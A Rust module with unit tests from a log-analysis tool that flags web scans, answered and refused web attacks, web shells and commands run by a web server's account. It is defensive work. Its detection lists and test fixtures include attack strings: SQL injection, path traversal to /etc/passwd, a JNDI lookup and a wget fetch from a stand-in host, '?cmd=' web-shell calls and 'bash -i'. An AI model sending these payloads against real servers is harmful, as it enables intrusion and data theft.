// what web servers log. anybody can ask a public server for anything, so a request says little by itself.
// what counts is whether the server answered it, and what its account did on the machine afterwards

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};

use chrono::Duration;

use super::auth::WEB_ACCOUNTS;
use super::finding::{Finding, Rule, list, times, unique};
use crate::core::telemetry_event::{EventType, Request, Severity, TelemetryEvent};
use crate::utils::text::cut;

// different pages it cannot have, asked for by one address in one visit
const SCAN_PAGES: usize = 20;
// a scanner that says so. one that looks at the start page and goes comes to every server, every day
const SCANNER_REQUESTS: usize = 5;
// many sites show one page for everything they do not know, and say 200. so many different addresses with
// an answer of the same size are such a page
const SAME_PAGE: usize = 5;
// one command alone can belong to the site itself
const LOOKING_AROUND: usize = 2;
// whoever uses a web shell calls it with commands. somebody who also just opened it did so once or twice
const JUST_OPENED: usize = 3;

const SCAN: Rule = Rule {
    name: "web_scan",
    severity: Severity::Medium,
    tactic: "reconnaissance",
    technique: "T1595.003",
    recommendation: "check that none of the pages it asked for exist by accident, and block the address if it does not stop",
};
const REFUSED: Rule = Rule {
    name: "web_attack_refused",
    severity: Severity::Medium,
    tactic: "reconnaissance",
    technique: "T1595.002",
    recommendation: "nothing got through. keep the software behind the site up to date, these requests come back with every new hole",
};
const ANSWERED: Rule = Rule {
    name: "web_attack_answered",
    severity: Severity::High,
    tactic: "initial access",
    technique: "T1190",
    recommendation: "repeat the request and see what the server gives away. if it is more than an ordinary page, close the hole and change every secret the site can read",
};
const WEB_SHELL: Rule = Rule {
    name: "web_shell",
    severity: Severity::Critical,
    tactic: "persistence",
    technique: "T1505.003",
    recommendation: "take the script off the server but keep a copy, and find out how it got there before the site goes back online",
};
const ACCOUNT_COMMANDS: Rule = Rule {
    name: "web_account_commands",
    severity: Severity::Critical,
    tactic: "execution",
    technique: "T1059.004",
    recommendation: "somebody runs commands through the web server: isolate the host and look for the page that lets them in",
};

// lowercase, and all parts of a group have to be there
const ATTACKS: &[(&str, &[&[&str]])] = &[
    (
        "path traversal",
        &[
            &["../.."],
            &["..\\.."],
            &["..;/"],
            &["/etc/passwd"],
            &["/etc/shadow"],
            &["/proc/self/"],
            &["win.ini"],
        ],
    ),
    (
        "sql injection",
        &[
            &["union select "],
            &["union all select "],
            &["union/**/"],
            &["union(select"],
            &["information_schema"],
            &["' or '"],
            &["or 1=1"],
            &["and 1=1"],
            &["'--"],
            &["sleep(", "select"],
            &["sleep(", "'"],
            &["pg_sleep("],
            &["waitfor delay"],
            &["extractvalue("],
            &["updatexml("],
            &["into outfile"],
            &["load_file("],
        ],
    ),
    (
        "code injection",
        &[
            &["${jndi:"],
            &["${${"],
            &["getruntime"],
            &["class.module.classloader"],
            &["php://"],
            &["data://text"],
            &["expect://"],
            &["<?php"],
            &["allow_url_include"],
            &["auto_prepend_file"],
            &["eval-stdin.php"],
            &["call_user_func"],
            &["/_ignition/execute-solution"],
        ],
    ),
    (
        "search for secrets",
        &[
            &["/.env"],
            &["/.git/"],
            &["/.svn/"],
            &["/.aws/"],
            &["/.ssh/"],
            &["/.htpasswd"],
            &["/id_rsa"],
            &["/wp-config"],
            &["/actuator/env"],
            &["/actuator/heapdump"],
        ],
    ),
];
const COMMAND_INJECTION: &str = "command injection";
const UPLOADED_SCRIPT: &str = "script among uploads";

// what these tools call themselves. a careful attacker changes the name, most do not
const SCANNERS: &[&str] = &[
    "sqlmap",
    "nikto",
    "nuclei",
    "gobuster",
    "dirbuster",
    "dirsearch",
    "feroxbuster",
    "ffuf",
    "wfuzz",
    "wpscan",
    "zgrab",
    "masscan",
    "nmap scripting engine",
    "openvas",
    "nessus",
    "acunetix",
];

// parameters web shells take their commands from
const SHELL_PARAMETERS: &[&str] = &["cmd", "exec", "execute", "command", "shell"];
// commands that say something without arguments
const SHORT_COMMANDS: &[&str] =
    &["id", "whoami", "uname", "pwd", "ls", "dir", "ps", "netstat", "ifconfig", "hostname"];
// also words that people look for: "python" and "cat food"
const LONG_COMMANDS: &[&str] = &[
    "cat", "wget", "curl", "nc", "ncat", "bash", "sh", "python", "python3", "perl", "php", "find",
    "chmod", "echo", "ping", "sleep", "sudo", "ip", "ss", "nslookup", "certutil",
];
pub(super) const SHELLS: &[&str] = &["sh", "bash", "dash", "ash", "zsh", "ksh"];

// folders for what visitors send in, where no program belongs
const UPLOADS: &[&str] = &["uploads", "userfiles", "attachments", "avatars"];
// kinds of files that a web server runs instead of sending them
const SCRIPTS: &[&str] =
    &["php", "php3", "php4", "php5", "php7", "phtml", "phar", "jsp", "jspx", "asp", "aspx", "ashx"];

// what a request is after, when it is not an ordinary one
pub fn signs(request: &Request) -> Vec<&'static str> {
    // no web server takes longer addresses, but a line in a syslog file can hold one
    let target = cut(&request.target, 8_192).to_ascii_lowercase();
    let agent = request.agent.to_ascii_lowercase();
    let mut found: Vec<&str> = ATTACKS
        .iter()
        .filter(|(_, groups)| groups.iter().any(|g| g.iter().all(|part| target.contains(part))))
        .map(|(what, _)| *what)
        .collect();
    if agent.contains("${jndi:") && !found.contains(&"code injection") {
        found.push("code injection");
    }
    // the function definition is shellshock
    if injects_command(&target) || agent.contains("() {") || shell_command(request).is_some() {
        found.push(COMMAND_INJECTION);
    }
    if is_uploaded_script(target.split('?').next().unwrap_or_default()) {
        found.push(UPLOADED_SCRIPT);
    }
    found
}

// the name of the program, without its folder
pub(super) fn first_word(text: &str) -> &str {
    let word = text.split_whitespace().next().unwrap_or_default();
    word.rsplit('/').next().unwrap_or(word)
}

fn is_command(text: &str) -> bool {
    let word = first_word(text);
    let arguments = text.trim().split_once(' ').map_or("", |(_, rest)| rest.trim());
    // a file, an option, a number, an address
    let is_exact = arguments.contains(|c: char| !c.is_alphabetic() && c != ' ');
    SHORT_COMMANDS.contains(&word) && (arguments.is_empty() || is_exact)
        || LONG_COMMANDS.contains(&word) && is_exact
}

// ";cat /etc/x", "| wget http..", "$(id)", but not the parameter in "/page;id=7". the last one is a line
// break the way printable writes it
fn injects_command(target: &str) -> bool {
    [";", "|", "`", "$(", "&&", "\\x0a"].iter().any(|separator| {
        target.split(separator).skip(1).any(|rest| {
            let end = rest.find([';', '|', '`', ')', '&', '\\']).unwrap_or(rest.len());
            is_command(&rest[..end])
        })
    })
}

// "/x.php?cmd=uname -a" to "uname -a"
fn shell_command(request: &Request) -> Option<&str> {
    let (_, query) = request.target.split_once('?')?;
    query.split('&').find_map(|pair| {
        let (name, value) = pair.split_once('=')?;
        let is_shell = SHELL_PARAMETERS.contains(&name.to_ascii_lowercase().as_str());
        (is_shell && is_command(value)).then_some(value)
    })
}

// "/uploads/2026/me.php". some sites put an empty index.php into every folder
fn is_uploaded_script(path: &str) -> bool {
    let Some((folders, file)) = path.rsplit_once('/') else { return false };
    let Some((name, kind)) = file.rsplit_once('.') else { return false };
    name != "index"
        && SCRIPTS.contains(&kind)
        && folders.split('/').any(|folder| UPLOADS.contains(&folder))
}

type Hit<'a> = (&'a TelemetryEvent, &'a Request);

pub fn detect(events: &[&TelemetryEvent]) -> Vec<Finding> {
    let hits: Vec<Hit> = events.iter().filter_map(|e| Some((*e, e.request.as_ref()?))).collect();
    let mut by_address: BTreeMap<&str, Vec<Hit>> = BTreeMap::new();
    for hit in &hits {
        if let Some(ip) = hit.0.source_ip.as_deref() {
            by_address.entry(ip).or_default().push(*hit);
        }
    }
    let site = Site::of(&hits);
    let mut findings = Vec::new();
    for (ip, hits) in by_address {
        for visit in hits.chunk_by(|a, b| b.0.timestamp - a.0.timestamp <= Duration::minutes(30)) {
            findings.extend(scan(ip, visit));
            findings.extend(attacks(ip, visit, &site));
        }
    }
    findings.extend(account_commands(events, &hits));
    findings
}

fn scan(ip: &str, visit: &[Hit]) -> Option<Finding> {
    if visit.len() < SCANNER_REQUESTS {
        return None;
    }
    let tool = visit.chunk_by(|a, b| a.1.agent == b.1.agent).find_map(|same| {
        let agent = same[0].1.agent.to_ascii_lowercase();
        SCANNERS.iter().find(|tool| agent.contains(**tool))
    });
    let missing: Vec<&Hit> = visit.iter().filter(|(_, r)| r.was_denied()).collect();
    let pages = unique(missing.iter().map(|(_, r)| r.path()));
    // behind a proxy everybody has the same address. there the pages that exist outnumber the others
    let is_scan = pages.len() >= SCAN_PAGES && missing.len() * 2 >= visit.len();
    if tool.is_none() && !is_scan {
        return None;
    }
    let mut what = format!("{} requests", visit.len());
    if !pages.is_empty() {
        let shown: Vec<String> = pages.iter().map(|page| cut(page, 60).to_string()).collect();
        what += &format!(
            ", {} for pages that do not exist or are closed: {}",
            missing.len(),
            list(&shown)
        );
    }
    if let Some(tool) = tool {
        what += &format!(". the browser calls itself {tool}");
    }
    let evidence = if missing.is_empty() { visit.iter().collect() } else { missing };
    let evidence = events(&evidence);
    Some(SCAN.finding(&[ip, "scan"], format!("web scan from {ip}"), what, Some(ip), &evidence))
}

// how big the ordinary answers of a page are, and who got them
#[derive(Default)]
struct Page<'a> {
    sizes: BTreeSet<u64>,
    visits: usize,
    visitors: HashSet<&'a str>,
}

impl Page<'_> {
    // the same page as always: as big as before, or nearly when its size hardly changes
    fn is_usual(&self, size: u64) -> bool {
        let (Some(smallest), Some(biggest)) = (self.sizes.first(), self.sizes.last()) else {
            return false;
        };
        let slack = smallest / 5;
        self.sizes.contains(&size)
            || biggest - smallest <= slack && (smallest - slack..=biggest + slack).contains(&size)
    }
}

// what is normal for the web servers in these logs
#[derive(Default)]
struct Site<'a> {
    // sizes of the page that stands in for all the ones that do not exist
    same_page: HashSet<(&'a str, u64)>,
    pages: HashMap<(&'a str, &'a str), Page<'a>>,
}

impl<'a> Site<'a> {
    fn of(hits: &[Hit<'a>]) -> Self {
        let mut site = Self::default();
        // most logs hold no answered attack, and then nobody asks
        if !hits.iter().any(|(e, r)| e.severity > Severity::Info && r.was_answered()) {
            return site;
        }
        let mut by_size: HashMap<(&str, u64), HashSet<&str>> = HashMap::new();
        for (event, request) in hits.iter().filter(|(_, r)| r.was_answered()) {
            let (host, size) = (event.hostname.as_str(), request.size);
            by_size.entry((host, size)).or_default().insert(request.path());
            if event.severity == Severity::Info {
                let page = site.pages.entry((host, request.path())).or_default();
                page.sizes.insert(size);
                page.visits += 1;
                page.visitors.extend(event.source_ip.as_deref());
            }
        }
        let same = by_size.into_iter().filter(|(_, pages)| pages.len() >= SAME_PAGE);
        site.same_page = same.map(|(key, _)| key).collect();
        site
    }

    fn page(&self, (event, request): &Hit<'a>) -> Option<&Page<'a>> {
        self.pages.get(&(event.hostname.as_str(), request.path()))
    }

    // something came back that others do not get
    fn gave_away(&self, hit: &Hit<'a>) -> bool {
        let (event, request) = hit;
        request.was_answered()
            && !self.same_page.contains(&(event.hostname.as_str(), request.size))
            && !self.page(hit).is_some_and(|page| page.is_usual(request.size))
    }

    // a page only this address knows. the start page ignores parameters it does not know
    fn is_hidden(&self, hit: &Hit<'a>) -> bool {
        let (event, request) = hit;
        let path = request.path();
        let ip = event.source_ip.as_deref().unwrap_or_default();
        let is_start = path == "/" || path.starts_with("/index.");
        let is_alone = |page: &Page| {
            page.visits <= JUST_OPENED && page.visitors.iter().all(|known| *known == ip)
        };
        !is_start && self.page(hit).is_none_or(is_alone)
    }

    fn is_shell(&self, hit: &Hit<'a>) -> bool {
        let request = hit.1;
        // an uploaded script that prints nothing ran all the same
        let is_script = is_uploaded_script(&request.path().to_ascii_lowercase());
        let took_command = is_script && request.was_accepted()
            || shell_command(request).is_some() && request.was_answered();
        took_command && self.is_hidden(hit)
    }
}

fn attacks<'a>(ip: &str, visit: &[Hit<'a>], site: &Site<'a>) -> Vec<Finding> {
    let suspicious = visit.iter().filter(|(e, _)| e.severity > Severity::Info);
    let (shells, rest): (Vec<&Hit>, Vec<&Hit>) = suspicious.partition(|hit| site.is_shell(hit));
    let (answered, refused): (Vec<&Hit>, Vec<&Hit>) =
        rest.into_iter().partition(|hit| site.gave_away(hit));
    let summary = |hits: &[&Hit]| {
        let kinds = unique(hits.iter().flat_map(|hit| signs(hit.1))).join(", ");
        let shown = cut(&hits[0].0.message, 200);
        match hits.len() {
            1 => format!("{kinds}: {shown}"),
            n => format!("{kinds}: {n} requests such as {shown}"),
        }
    };

    let mut findings = Vec::new();
    if !refused.is_empty() {
        findings.push(REFUSED.finding(
            &[ip, "refused"],
            format!("web attacks from {ip} were refused"),
            summary(&refused),
            Some(ip),
            &events(&refused),
        ));
    }
    if !answered.is_empty() {
        findings.push(ANSWERED.finding(
            &[ip, "answered"],
            format!("a web attack from {ip} got an answer"),
            summary(&answered),
            Some(ip),
            &events(&answered),
        ));
    }
    let mut by_page: BTreeMap<(&str, &str), Vec<&Hit>> = BTreeMap::new();
    for hit in shells {
        by_page.entry((&hit.0.hostname, hit.1.path())).or_default().push(hit);
    }
    for ((host, path), hits) in by_page {
        let commands = hits.iter().filter_map(|hit| shell_command(hit.1));
        let commands = unique(commands.map(|command| cut(command, 80)));
        let what = match commands.len() {
            0 => format!("{ip} called this script {}, nobody else did", times(hits.len())),
            _ => format!("{ip} sent it commands and got answers: {}", list(&commands)),
        };
        findings.push(WEB_SHELL.finding(
            &[host, path],
            format!("web shell at {} on {host}", cut(path, 80)),
            what,
            Some(ip),
            &events(&hits),
        ));
    }
    findings
}

fn events<'a>(hits: &[&Hit<'a>]) -> Vec<&'a TelemetryEvent> {
    hits.iter().map(|hit| hit.0).collect()
}

// "sh -c id; uname -a" to "id" and "uname -a"
fn steps(command: &str) -> impl Iterator<Item = &str> {
    let is_shell = SHELLS.contains(&first_word(command));
    let script = command.split_once(" -c ").filter(|_| is_shell).map_or(command, |(_, rest)| rest);
    script
        .split([';', '|', '&', '`', '(', ')', '\n'])
        .map(str::trim)
        .filter(|step| !step.is_empty())
}

// what people type who want to know where they have ended up. the short forms that scripts use, such as
// "id -u" and "uname -s", are not here
fn looks_around(step: &str) -> bool {
    let rest = step.split_once(' ').map_or("", |(_, rest)| rest.trim());
    match first_word(step) {
        "whoami" | "ifconfig" | "netstat" | "w" | "who" | "last" | "lastlog" => true,
        "id" | "pwd" | "hostname" | "ls" => rest.is_empty() || rest.starts_with("-l"),
        "uname" => rest == "-a",
        "ps" => !rest.is_empty(),
        "ip" => rest.starts_with(['a', 'r']),
        "cat" => rest.starts_with("/etc/") || rest.starts_with("/proc/"),
        "sudo" => rest == "-l",
        "find" => rest.starts_with("/ ") && rest.contains("-perm"),
        _ => false,
    }
}

// a shell somebody sits in front of. "sendmail -t -i" is how php sends mail
fn is_interactive(command: &str) -> bool {
    let options =
        |step: &str| step.split(' ').skip(1).take_while(|w| w.starts_with('-')).any(|w| w == "-i");
    steps(command).any(|step| SHELLS.contains(&first_word(step)) && options(step))
        || command.contains("pty.spawn")
        || command.starts_with("script -q")
}

// what the site itself would hardly run
fn telling(command: &str) -> Vec<&str> {
    if is_interactive(command) {
        return vec![command];
    }
    steps(command).filter(|step| looks_around(step)).collect()
}

// a command of a web server's account that somebody else must have asked for
pub fn is_telling(event: &TelemetryEvent) -> bool {
    event.event_type == EventType::ProcessExecution
        && event.username.as_deref().is_some_and(|user| WEB_ACCOUNTS.contains(&user))
        && event.command.as_deref().is_some_and(|command| !telling(command).is_empty())
}

// needs auditd, with a rule that logs what is started
fn account_commands(events: &[&TelemetryEvent], hits: &[Hit]) -> Vec<Finding> {
    let mut by_account: BTreeMap<(&str, &str), Vec<&TelemetryEvent>> = BTreeMap::new();
    for &event in events.iter().filter(|e| is_telling(e)) {
        let user = event.username.as_deref().unwrap_or_default();
        by_account.entry((&event.hostname, user)).or_default().push(event);
    }
    let mut findings = Vec::new();
    for ((host, user), commands) in by_account {
        for session in commands.chunk_by(|a, b| b.timestamp - a.timestamp <= Duration::minutes(30))
        {
            let typed = || session.iter().filter_map(|e| e.command.as_deref());
            let mut known = HashSet::new();
            let new = typed().flat_map(telling).filter(|step| known.insert(*step));
            let shown: Vec<String> = new.map(|step| cut(step, 80).to_string()).collect();
            if shown.len() < LOOKING_AROUND && !typed().any(is_interactive) {
                continue;
            }
            let from = who_asked(session, hits);
            findings.push(ACCOUNT_COMMANDS.finding(
                &[host, user],
                format!("{user} ran commands on {host}"),
                format!("the account of the web server looked around: {}", list(&shown)),
                from,
                session,
            ));
        }
    }
    findings
}

// the one address whose suspicious requests the server was busy with when the commands ran
fn who_asked<'a>(commands: &[&TelemetryEvent], hits: &[Hit<'a>]) -> Option<&'a str> {
    let near = Duration::seconds(3);
    let mut asked = BTreeSet::new();
    // the first commands tell. looking at every request for each one of a flood would take hours
    for command in commands.iter().take(20) {
        let from = hits.partition_point(|(e, _)| e.timestamp < command.timestamp - near);
        let then = hits[from..].iter().take_while(|(e, _)| e.timestamp <= command.timestamp + near);
        let suspicious = then.filter(|(e, r)| {
            e.severity > Severity::Info && r.was_answered() && e.hostname == command.hostname
        });
        asked.extend(suspicious.filter_map(|(e, _)| e.source_ip.as_deref()));
    }
    (asked.len() == 1).then(|| asked.pop_first()).flatten()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::parse_lines;

    fn found(lines: &[String]) -> Vec<Finding> {
        let mut events = parse_lines(lines.iter().map(String::as_str), "t");
        for event in events.iter_mut().filter(|e| e.hostname.is_empty()) {
            event.hostname = "web".into();
        }
        super::super::detect(&events)
    }

    fn rules(lines: &[String]) -> Vec<String> {
        found(lines).into_iter().map(|f| f.rule).collect()
    }

    fn get(second: usize, ip: &str, target: &str, status: u16, size: u64) -> String {
        format!(
            r#"{ip} - - [10/Mar/2026:10:{:02}:{:02} +0000] "GET {target} HTTP/1.1" {status} {size} "-" "Mozilla/5.0""#,
            second / 60,
            second % 60
        )
    }

    // what auditd writes for a program that was started, on the machine and at the time of the requests
    fn ran(second: usize, account: u32, command: &str) -> [String; 3] {
        let stamp = format!("msg=audit({}.100:{}):", 1_773_136_800 + second, 500 + second);
        let arguments: Vec<String> = match command.strip_prefix("sh -c ") {
            Some(script) => vec!["sh".into(), "-c".into(), script.into()],
            None => command.split(' ').map(String::from).collect(),
        };
        let hex = |text: &String| text.bytes().map(|b| format!("{b:02X}")).collect::<String>();
        let shown: Vec<String> =
            arguments.iter().enumerate().map(|(i, a)| format!("a{i}={}", hex(a))).collect();
        [
            format!("type=SYSCALL {stamp} success=yes pid=9 auid=4294967295 uid={account}"),
            format!("type=EXECVE {stamp} argc={} {}", arguments.len(), shown.join(" ")),
            format!("type=CWD {stamp} cwd=\"/\""),
        ]
    }

    #[test]
    fn names_what_a_request_is_after() {
        for (target, sign) in [
            ("/download?file=../../../../etc/passwd", "path traversal"),
            ("/a/%252e%252e/%252e%252e/etc/hosts", "path traversal"),
            ("/item?id=7%27%20UNION%20SELECT%20user,password%20FROM%20users--", "sql injection"),
            ("/item?id=7'+AND+SLEEP(5)--+", "sql injection"),
            ("/?x=${jndi:ldap://9.9.9.9/a}", "code injection"),
            ("/ping?host=127.0.0.1;cat+/etc/hosts", "command injection"),
            ("/ping?host=$(id)", "command injection"),
            ("/ping?host=1|/usr/bin/wget%20http://9.9.9.9/a", "command injection"),
            ("/a.php?cmd=uname+-a", "command injection"),
            ("/.git/config", "search for secrets"),
            ("/wp-content/Uploads/2026/03/x1.PHP?a=WyJpZCJd", "script among uploads"),
        ] {
            let line = get(0, "9.9.9.9", target, 404, 9);
            let event = &parse_lines([line.as_str()].into_iter(), "t")[0];
            assert_eq!(signs(event.request.as_ref().unwrap()), [sign], "{target}");
            assert_eq!(event.severity, Severity::Medium);
        }
    }

    #[test]
    fn ordinary_requests_have_no_signs() {
        for target in [
            "/",
            "/shop/product;id=7?color=blue",
            "/search?q=credit+union+selection",
            "/search?q=rock+%27n%27+roll+%26+soul",
            "/search?q=cat+food;+dog+food",
            "/docs/../about",
            "/api/v1/items?sort=name&dir=asc&page=2",
            "/list?cat=5&command=12&exec=fast",
            "/install?shell=bash",
            "/courses?skill=java;python;php",
            "/search?q=dog+food;+cat+food",
            "/.well-known/acme-challenge/x1",
            "/uploads/2026/cat.jpg",
            "/wp-content/uploads/index.php",
            "/help/uploads.php",
        ] {
            let line = get(0, "9.9.9.9", target, 200, 9);
            let event = &parse_lines([line.as_str()].into_iter(), "t")[0];
            assert!(signs(event.request.as_ref().unwrap()).is_empty(), "{target}");
        }
    }

    #[test]
    fn many_missing_pages_are_a_scan() {
        let missing = |n: usize| -> Vec<String> {
            (0..n).map(|i| get(i, "9.9.9.9", &format!("/old{i}"), 404, 9)).collect()
        };
        assert_eq!(rules(&missing(SCAN_PAGES)), ["web_scan"]);
        assert!(rules(&missing(SCAN_PAGES - 1)).is_empty());
        // the same broken link over and over
        let broken: Vec<String> =
            (0..90).map(|i| get(i, "9.9.9.9", "/favicon.ico", 404, 9)).collect();
        assert!(rules(&broken).is_empty());
        // a proxy in front of the server, with a few broken links among a lot of ordinary visits
        let mut busy = missing(SCAN_PAGES);
        busy.extend((0..60).map(|i| get(30 + i, "9.9.9.9", "/shop", 200, 900)));
        assert!(rules(&busy).is_empty());
    }

    #[test]
    fn a_scanner_says_who_it_is() {
        let line = |second| {
            get(second, "9.9.9.9", "/", 200, 900)
                .replace("Mozilla/5.0", "sqlmap/1.8 (https://sqlmap.org)")
        };
        let lines: Vec<String> = (0..SCANNER_REQUESTS).map(line).collect();
        assert_eq!(rules(&lines), ["web_scan"]);
        assert!(rules(&lines[1..]).is_empty());
    }

    #[test]
    fn it_matters_whether_the_server_answered() {
        let attack = |status, size| get(5, "9.9.9.9", "/item?id=1+or+1=1", status, size);
        assert_eq!(rules(&[attack(403, 9)]), ["web_attack_refused"]);
        assert_eq!(rules(&[attack(301, 9)]), ["web_attack_refused"]);
        assert_eq!(rules(&[attack(200, 0)]), ["web_attack_refused"]);
        assert_eq!(rules(&[attack(200, 9).replace("GET", "HEAD")]), ["web_attack_refused"]);
        assert_eq!(rules(&[attack(200, 9)]), ["web_attack_answered"]);
        // this site shows its start page for everything
        let mut same: Vec<String> =
            (0..SAME_PAGE).map(|i| get(i, "8.8.4.4", &format!("/page{i}"), 200, 512)).collect();
        same.push(attack(200, 512));
        assert_eq!(rules(&same), ["web_attack_refused"]);
    }

    #[test]
    fn an_answer_like_always_gives_nothing_away() {
        let visits = |sizes: [u64; 3]| -> Vec<String> {
            sizes
                .iter()
                .enumerate()
                .map(|(i, size)| get(i, "8.8.4.4", "/item?id=1", 200, *size))
                .collect()
        };
        let with = |mut lines: Vec<String>, size| {
            lines.push(get(5, "9.9.9.9", "/item?id=1+or+1=1", 200, size));
            rules(&lines)
        };
        assert_eq!(with(visits([5000, 5100, 5040]), 5080), ["web_attack_refused"]);
        assert_eq!(with(visits([5000, 5100, 5040]), 9000), ["web_attack_answered"]);
        // answers of this page have any size. then only the very same one says no
        assert_eq!(with(visits([200, 90000, 5040]), 5080), ["web_attack_answered"]);
        assert_eq!(with(visits([200, 90000, 5040]), 5040), ["web_attack_refused"]);
    }

    #[test]
    fn a_page_that_takes_commands_is_a_web_shell() {
        let shell = |second, path: &str| get(second, "9.9.9.9", &format!("{path}?cmd=id"), 200, 54);
        let one = found(&[shell(1, "/a.php"), shell(4, "/a.php")]);
        assert_eq!(one.len(), 1);
        assert_eq!((one[0].rule.as_str(), one[0].count), ("web_shell", 2));
        assert_eq!(one[0].title, "web shell at /a.php on web");
        assert!(one[0].description.ends_with("got answers: id"), "{}", one[0].description);
        // a page others use too, and the start page: they get the parameter and do nothing with it
        let other = get(0, "8.8.4.4", "/shop.php", 200, 9000);
        assert_eq!(rules(&[other, shell(1, "/shop.php")]), ["web_attack_answered"]);
        assert_eq!(rules(&[shell(1, "/index.php")]), ["web_attack_answered"]);
        // behind a proxy that hides them, everybody has one address
        let mut hidden: Vec<String> =
            (0..=JUST_OPENED).map(|i| get(i, "9.9.9.9", "/shop.php", 200, 9000)).collect();
        hidden.push(shell(9, "/shop.php"));
        assert_eq!(rules(&hidden), ["web_attack_answered"]);
        // a scanner trying names
        assert_eq!(rules(&[shell(1, "/x.php").replace(" 200 ", " 404 ")]), ["web_attack_refused"]);
        // nobody can read what is sent to this one, but it has no business where it is
        for size in [54, 0] {
            let encoded = found(&[get(1, "9.9.9.9", "/uploads/a.php?q=WyJpZCJd", 200, size)]);
            assert_eq!(encoded[0].rule, "web_shell");
            assert_eq!(encoded[0].description, "9.9.9.9 called this script once, nobody else did");
        }
    }

    #[test]
    fn the_account_of_the_web_server_does_not_look_around() {
        let by = |account: u32, commands: &[&str]| -> Vec<String> {
            let lines: Vec<String> =
                commands.iter().enumerate().flat_map(|(i, c)| ran(i, account, c)).collect();
            rules(&lines)
        };
        const WEB: u32 = 33;
        assert_eq!(by(WEB, &["sh -c id", "id", "sh -c uname -a"]), ["web_account_commands"]);
        assert!(by(WEB, &["sh -c id; convert a.png b.png", "id"]).is_empty());
        for command in ["bash -i", "sh -c bash -i", "/bin/sh -i"] {
            assert_eq!(by(WEB, &[command]), ["web_account_commands"], "{command}");
        }
        assert!(by(1000, &["id", "uname -a", "bash -i"]).is_empty());
        // what sites do run
        for command in [
            "sh -c /usr/sbin/sendmail -t -i",
            "sh -c id",
            "php /var/www/html/cron.php",
            "sh -c convert in.png -resize 50% out.png",
            "sh -c uname -s; id -u",
        ] {
            assert!(by(WEB, &[command, command]).is_empty(), "{command}");
        }
    }

    #[test]
    fn commands_belong_to_whoever_asked_for_them() {
        let from = |lines: &[String]| {
            found(lines).into_iter().find(|f| f.rule == "web_account_commands").unwrap().source_ip
        };
        let request = |second, ip| get(second, ip, "/a.php?x=;id", 200, 54);
        let mut lines = vec![request(10, "9.9.9.9"), get(10, "8.8.4.4", "/", 200, 900)];
        lines.extend([ran(10, 33, "sh -c id"), ran(12, 33, "sh -c uname -a")].concat());
        assert_eq!(from(&lines).as_deref(), Some("9.9.9.9"));
        // two at once, then nobody can say which of them it was
        lines.push(request(11, "7.7.7.7"));
        assert_eq!(from(&lines), None);
        lines = vec![request(90, "9.9.9.9")];
        lines.extend([ran(10, 33, "sh -c id"), ran(12, 33, "sh -c uname -a")].concat());
        assert_eq!(from(&lines), None);
    }
}
